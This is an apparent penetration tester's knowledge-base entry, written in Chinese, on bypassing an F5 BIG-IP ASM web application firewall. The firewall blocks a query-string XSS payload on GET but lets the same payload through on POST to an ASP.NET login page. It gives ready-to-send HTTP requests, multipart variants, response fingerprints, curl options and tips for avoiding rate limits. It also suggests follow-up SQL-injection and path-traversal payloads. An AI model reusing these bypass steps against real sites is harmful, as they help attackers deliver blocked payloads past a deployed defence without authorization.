# F5 BIG-IP ASM 查询串签名只对 GET 生效 → POST 携带同一被拦载荷直达 ASP.NET

> 一句话：同一段查询串，GET 被 ASM 的 9819 拦下，改成 POST 就原样进源站。
> 缺口是**方法覆盖不一致**，与请求体如何构造无关（urlencoded / 规范 multipart / 畸形 multipart 三种体都通过）。
>
> 影响边界：**边缘控制绕过原语**。ASP.NET Request Validation 只拦标记类，不拦 SQL/路径语法；
> 本次未取得数据、会话、权限。定级 low。

---

## 0. 适用前提

1. 前置 F5 BIG-IP ASM，拦截页为固定长度 HTML：
   `HTTP/1.1 200 OK` + `Content-Length: 9819` + `<title>Solicitud Rechazada</title>`，
   响应头**只有** `Cache-Control / Connection / Content-Type / Pragma / Content-Length`，
   没有 `X-OneAgent-JS-Injection`、`Set-Cookie: dtCookie=`、`Set-Cookie: TS0*`。
2. 源站为 IIS + ASP.NET（本例 WebForms 登录页，带 Dynatrace OneAgent）。
3. 你怀疑 ASM 是按**查询串内容**做的签名/规则（而不是路径 ACL、不是体签名）。
4. 匿名可达，无需账号 / Cookie / Token。

## 1. 客户端开关

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' --max-time 20 -H "User-Agent: $UA" ...
```

| 开关 | 作用 | 不加的后果 |
|---|---|---|
| `--noproxy '*'` | 直连，绕过本机 fake-ip / 企业代理 | 拿到代理页，假 200 / 假 9819 |
| `-k` 或 TLS `SECLEVEL=1` | 目标可能只提供老套件 | TLS 握手失败，误判「站点不存在」 |
| 间隔 ≥4s、单线程 | ASM 会按频率加严 | 基线漂移，对照矩阵失真 |

> 用能精确控制「查询串原样、方法可变」的客户端：Python `http.client` / raw TLS 直连最稳；
> curl 也可以，但不要把查询串挪进 `-d` 体里——那就测不到本条了。

## 2. 三态对照（全部核心）

统一 URL：`/mdu/login/login.aspx?Source=%3Cscript%3Ealert(1)%3C/script%3E`

### 2.1 态 A：GET —— 被 ASM 拦（基线）

```http
GET /mdu/login/login.aspx?Source=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
Host: <HOST>
User-Agent: <UA>
Accept: text/html
```

期望：

```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 9819
Cache-Control: no-cache
Connection: close
Pragma: no-cache
```

正文 `Solicitud Rechazada`；**没有** `X-OneAgent-JS-Injection`、**没有** `dtCookie`、**没有** `TS0*`。
⇒ 请求被 ASM 终止，从未到源站。

### 2.2 态 B：POST + urlencoded —— 穿过 ASM 到源站

```http
POST /mdu/login/login.aspx?Source=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
Host: <HOST>
User-Agent: <UA>
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

__EVENTTARGET=&__EVENTARGUMENT=&zzq=1
```

期望：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 18063
X-OneAgent-JS-Injection: true
Set-Cookie: dtCookie=...
```

标题变成应用页标题（本例「Módulo de Usuarios」），正文含 ASP.NET Request Validation 报错：

```text
A potentially dangerous Request.QueryString value was detected from the client (Source="<script>alert(1)</sc...")
```

⇒ 查询串原样进入 ASP.NET 处理链，ASM 的查询串签名未执行。

### 2.3 态 C：POST + **全规范** multipart —— 同样通过（关键的阴性对照）

```http
POST /mdu/login/login.aspx?Source=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1
Host: <HOST>
User-Agent: <UA>
Content-Type: multipart/form-data; boundary="zz q b0undary7a1"
Content-Length: <N>

--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTTARGET"

--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTARGUMENT"

--zz q b0undary7a1--
```

期望：与态 B 同构（本例 200 / 18063B / 同一 Request Validation 报错）。

> 这一步是判定归属的关键：**每个 part 都规范**却依然通过 ⇒ 通过的原因不可能来自
> 「畸形 multipart 让 ASM 解析失败 fail-open」，只能来自「该方法根本没走查询串签名」。

### 2.4 态 D：POST + 畸形 multipart —— 也通过（用于排除混淆）

第 1 个 part 规范，第 2 个 part 起只写裸 `name=`：

```http
Content-Type: multipart/form-data; boundary="zz q b0undary7a1"

--zz q b0undary7a1
Content-Disposition: form-data; name="__EVENTTARGET"

--zz q b0undary7a1
name="__EVENTARGUMENT"

--zz q b0undary7a1--
```

期望：200 / 18064B / 同一 Request Validation 报错。
⇒ 与体签名无关；B/C/D 三种体并列通过，锚定「方法维」结论。

## 3. 良性定标（证明响应差异不是噪声）

| 请求 | 期望 |
|---|---|
| `POST ...?Source=zzq28567` | 200 / 17878B，form action 反射 `login.aspx?Source=zzq28567` |
| `POST ...?Source=zzq%2728567` | 200 / 17879B，action=`login.aspx?Source=zzq'28567`，无业务层报错/分叉 |

定标用于证明：POST 状态下应用会**原样回落**查询串到 form action，
后续看到的 18063B 与 Request Validation 文案是「载荷进来了」，不是随机漂移。

## 4. 判据速查

| 观察 | 结论 |
|---|---|
| 200 / 9819B / 无 `X-OneAgent`·`dtCookie`·`TS0*` | ASM 拦截，请求未到源站 |
| `X-OneAgent-JS-Injection: true` + `dtCookie` + 应用页标题 | 已到 IIS/ASP.NET |
| 正文出现 Request Validation 文案 | 查询串确实进入了 ASP.NET 请求上下文 |
| GET 9819 而 POST 非 9819 | 方法覆盖缺口（本条） |
| GET/POST 都 9819，仅畸形 multipart 非 9819 | 那是体签名 fail-open，不是本条 |

## 5. 影响与下一步

- 成立：ASM 对查询串内容的控制在 POST 信道缺失，可把 GET 侧被拦下的**非标记类**参数载荷
  （SQL 语法、路径片段、业务字段异常值）投递到源站。
- 不成立（本例实测）：未取得数据、会话、权限。
- 下一步（本条验证时未完成）：换掉脚本标记，用 `' OR '1'='1`、`..%2f` 这类不含 `<`/`>` 的载荷，
  观察是否越过 Request Validation 进入业务解析层，并比对 GET/POST 的服务端处理结果与日志，
  以确认是否存在实际业务影响。
- 注意：ASP.NET Request Validation 只拦标记类，**不等价于** F5 ASM 的完整查询串安全控制，
  不能因为应用层报错就判定「边缘仍在防」。

## 6. 常见失败原因

1. 把查询串写进了 POST 体（`-d`）→ 查询串消失，测的是体签名，方向就跑偏了。
2. 只做 GET 和 urlencoded 两态，没做「全规范 multipart」→ 无法排除「是不是畸形体 fail-open」。
3. 走本机代理 → 拿到代理页，假 200 / 假 9819。
4. 复用被 ASM 拉黑/加严的出口或高频连打 → 基线不再是 9819，整张对照矩阵作废。
5. 用 `-L` 跟随 → 拦截页与源站页混淆，判据必须落在第一跳响应头上。
6. 只比状态码 → 两者都是 200，必须比 Content-Length、响应头、title。

## 7. 与同目标其它 F5 绕过的关系（互不替代）

- **查询串签名 × 方法**（本条）：同一查询串 GET 拦、POST 放行。
- **请求体签名 fail-open**（畸形 multipart 缺 `Content-Disposition`）：见 kb
  `f5-asm-multipart-missing-content-disposition-body-signature`，只影响体帧维。
- **URL×方法 ACL**（GET/POST 拦、换 PATCH）：见 kb `f5-asm-url-method-acl-patch-bypass-aes-envelope-idpersona`。
- **字面 URI 签名**（`;/`、`%20/`）：见 kb `f5-asm-literal-uri-signature-bypass-iis-not-renormalized-no`。

遇到「同一类载荷在 A 信道被拦、B 信道放行」时，先用三态（原信道 / 换方法 / 全规范体）
把控制面钉死在路径维、方法维还是体维，再决定用哪条原语。